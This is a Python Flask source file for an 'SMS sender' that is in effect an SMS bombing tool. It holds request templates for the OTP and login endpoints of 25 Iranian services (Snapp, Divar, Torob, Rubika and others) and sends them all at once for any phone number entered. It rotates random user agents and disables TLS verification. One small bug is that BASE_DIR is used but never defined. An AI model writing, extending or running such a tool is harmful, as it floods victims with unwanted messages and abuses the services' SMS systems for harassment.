"""
SMS SALEH - Cyber SMS Sender
⚠️ فقط روی localhost اجرا کنید
"""

from flask import Flask, request, jsonify, send_from_directory
import json
import requests
import re
import os
from threading import Thread
from user_agent import generate_user_agent
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

app = Flask(__name__)

# ─────────────────────── سرویس‌ها (۲۵ سرویس) ───────────────────────
SERVICES_JSON = """
[
  {"name": "Tapsi", "method": "POST", "url": "https://tap33.me/api/v2/user",
   "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
   "payload": {"credential": {"phoneNumber": "{local}", "role": "PASSENGER"}}},
  {"name": "Snapp", "method": "POST", "url": "https://app.snapp.taxi/api/api-passenger-oauth/v3/mutotp",
   "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
   "payload": {"cellphone": "{cc}"}},
  {"name": "Torob", "method": "GET", "url": "https://api.torob.com/a/phone/send-pin/",
   "headers": {"User-Agent": "{ua}"}, "params": {"phone_number": "{local}"}},
  {"name": "Divar", "method": "POST", "url": "https://api.divar.ir/v5/auth/authenticate",
   "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
   "payload": {"phone": "{intl}"}},
  {"name": "Digikala Jet", "method": "POST", "url": "https://api.digikalajet.ir/user/login-register/",
   "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
   "payload": {"phone": "{local}"}},
  {"name": "Sheypoor", "method": "POST", "url": "https://www.sheypoor.com/auth",
   "headers": {"Content-Type": "application/x-www-form-urlencoded", "User-Agent": "{ua}"},
   "data": {"username": "{local}"}},
  {"name": "BaSalam", "method": "POST", "url": "https://api.basalam.com/user",
   "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
   "payload": {"variables": {"mobile": "{local}"}, "query": "mutation verificationCodeRequest($mobile: MobileScalar!) { mobileVerificationCodeRequest(mobile: $mobile) { success } }"}},
  {"name": "SnappFood", "method": "POST", "url": "https://snappfood.ir/mobile/v2/user/loginMobileWithNoPass",
   "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
   "payload": {"cellphone": "{local}", "client": "PWA"}},
  {"name": "ShahrFarsh", "method": "POST", "url": "https://shahrfarsh.com/Account/Login",
   "headers": {"Content-Type": "application/x-www-form-urlencoded", "User-Agent": "{ua}"},
   "data": {"phoneNumber": "{local}"}},
  {"name": "Alopeyk Safir", "method": "POST", "url": "https://api.alopeyk.com/safir-service/api/v1/login",
   "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
   "payload": {"phone": "{local}"}},
  {"name": "GapFilm", "method": "POST", "url": "https://core.gapfilm.ir/api/v3.1/Account/Login",
   "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
   "payload": {"Type": 3, "Username": "{intl}", "SourceChannel": "GF_WebSite"}},
  {"name": "Otaghak", "method": "POST", "url": "https://core.otaghak.com/odata/Otaghak/Users/SendVerificationCode",
   "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
   "payload": {"userName": "{local}"}},
  {"name": "Achareh", "method": "POST", "url": "https://api.achareh.co/v2/accounts/login/",
   "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
   "payload": {"phone": "98{cc}"}},
  {"name": "Lendo", "method": "POST", "url": "https://api.lendo.ir/api/customer/auth/send-otp",
   "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
   "payload": {"mobile": "{local}"}},
  {"name": "Dastaneman", "method": "POST", "url": "https://dastaneman.com/User/SendCode",
   "headers": {"Content-Type": "application/x-www-form-urlencoded", "User-Agent": "{ua}"},
   "data": {"mobile": "0098{cc}"}},
  {"name": "Account724", "method": "POST", "url": "https://account724.com/wp-admin/admin-ajax.php",
   "headers": {"Content-Type": "application/x-www-form-urlencoded", "User-Agent": "{ua}"},
   "data": {"action": "stm_login_register", "type": "mobile", "input": "{local}"}},
  {"name": "Jabama", "method": "POST", "url": "https://taraazws.jabama.com/api/v4/account/send-code",
   "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
   "payload": {"mobile": "{local}"}},
  {"name": "Zarinplus", "method": "POST", "url": "https://api.zarinplus.com/user/zarinpal-login",
   "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
   "payload": {"phone_number": "98{cc}"}},
  {"name": "Pinket", "method": "POST", "url": "https://pinket.com/api/cu/v2/phone-verification",
   "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
   "payload": {"phoneNumber": "{local}"}},
  {"name": "Balad", "method": "POST", "url": "https://account.api.balad.ir/api/web/auth/login/",
   "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
   "payload": {"phone_number": "{local}", "os_type": "W"}},
  {"name": "Sibche", "method": "POST", "url": "https://api.sibche.com/profile/sendCode",
   "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
   "payload": {"mobile": "{local}"}},
  {"name": "Tapsi Drivers", "method": "POST", "url": "https://api.tapsi.ir/api/v2.2/user",
   "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
   "payload": {"credential": {"phoneNumber": "{local}", "role": "DRIVER"}, "otpOption": "SMS"}},
  {"name": "Snapp Market", "method": "POST", "url": "https://api.snapp.market/mart/v1/user/loginMobileWithNoPass",
   "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
   "params": {"cellphone": "{local}"}},
  {"name": "Rubika", "method": "POST", "url": "https://messengerg2c4.iranlms.ir/",
   "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
   "payload": {"api_version": "3", "method": "sendCode", "data": {"phone_number": "{intl}", "send_type": "SMS"}}},
  {"name": "Bale", "method": "POST", "url": "https://api.bale.ai/v1/users/login",
   "headers": {"Content-Type": "application/json", "User-Agent": "{ua}"},
   "payload": {"phone_number": "{intl}", "send_type": "SMS"}}
]
"""

SERVICES = json.loads(SERVICES_JSON)


# ─────────────────────── منطق ───────────────────────
def normalize_phone(phone):
    phone = re.sub(r'\s+', '', phone.strip())
    if re.match(r'^\+989[0-9]{9}$', phone): cc = phone[3:]
    elif re.match(r'^989[0-9]{9}$', phone): cc = phone[2:]
    elif re.match(r'^09[0-9]{9}$', phone): cc = phone[1:]
    elif re.match(r'^9[0-9]{9}$', phone): cc = phone
    else: return None
    return {"cc": cc, "local": f"0{cc}", "intl": f"+98{cc}", "ua": generate_user_agent()}


def render(value, ctx):
    if isinstance(value, str):
        return (value.replace("{cc}", ctx["cc"])
                     .replace("{local}", ctx["local"])
                     .replace("{intl}", ctx["intl"])
                     .replace("{ua}", ctx["ua"]))
    if isinstance(value, dict):
        return {k: render(v, ctx) for k, v in value.items()}
    if isinstance(value, list):
        return [render(v, ctx) for v in value]
    return value


def send_one(svc, ctx):
    try:
        url = render(svc["url"], ctx)
        method = svc.get("method", "POST").upper()
        headers = render(svc.get("headers", {}), ctx)
        kwargs = {"timeout": 5, "headers": headers, "verify": False}
        if "payload" in svc:
            kwargs["json"] = render(svc["payload"], ctx)
        elif "params" in svc:
            kwargs["params"] = render(svc["params"], ctx)
        elif "data" in svc:
            kwargs["data"] = render(svc["data"], ctx)
        r = requests.request(method, url, **kwargs)
        return {"name": svc["name"], "status": r.status_code, "ok": r.status_code == 200}
    except Exception as e:
        return {"name": svc["name"], "status": 0, "ok": False, "error": type(e).__name__}


# ─────────────────────── روت‌ها ───────────────────────
@app.route("/")
def index():
    return send_from_directory(os.path.dirname(os.path.abspath(__file__)), "index.html")


@app.route("/logo.png")
def logo():
    return send_from_directory(os.path.dirname(os.path.abspath(__file__)), "logo.png")


@app.route("/manifest.json")
def manifest():
    return send_from_directory(BASE_DIR, "manifest.json",
                               mimetype="application/manifest+json")


@app.route("/sw.js")
def sw():
    return send_from_directory(BASE_DIR, "sw.js",
                               mimetype="application/javascript")


@app.route("/send", methods=["POST"])
def send():
    data = request.get_json()
    phone = data.get("phone", "")
    ctx = normalize_phone(phone)
    if not ctx:
        return jsonify({"error": "شماره نامعتبر است"}), 400

    results = []
    threads = []

    def worker(svc):
        results.append(send_one(svc, ctx))

    for svc in SERVICES:
        t = Thread(target=worker, args=(svc,), daemon=True)
        t.start()
        threads.append(t)

    for t in threads:
        t.join(timeout=10)

    results.sort(key=lambda x: (not x["ok"], x["name"]))
    return jsonify({"results": results})


if __name__ == "__main__":
    # فقط برای اجرای محلی
    app.run(host="0.0.0.0", port=5000, debug=False)
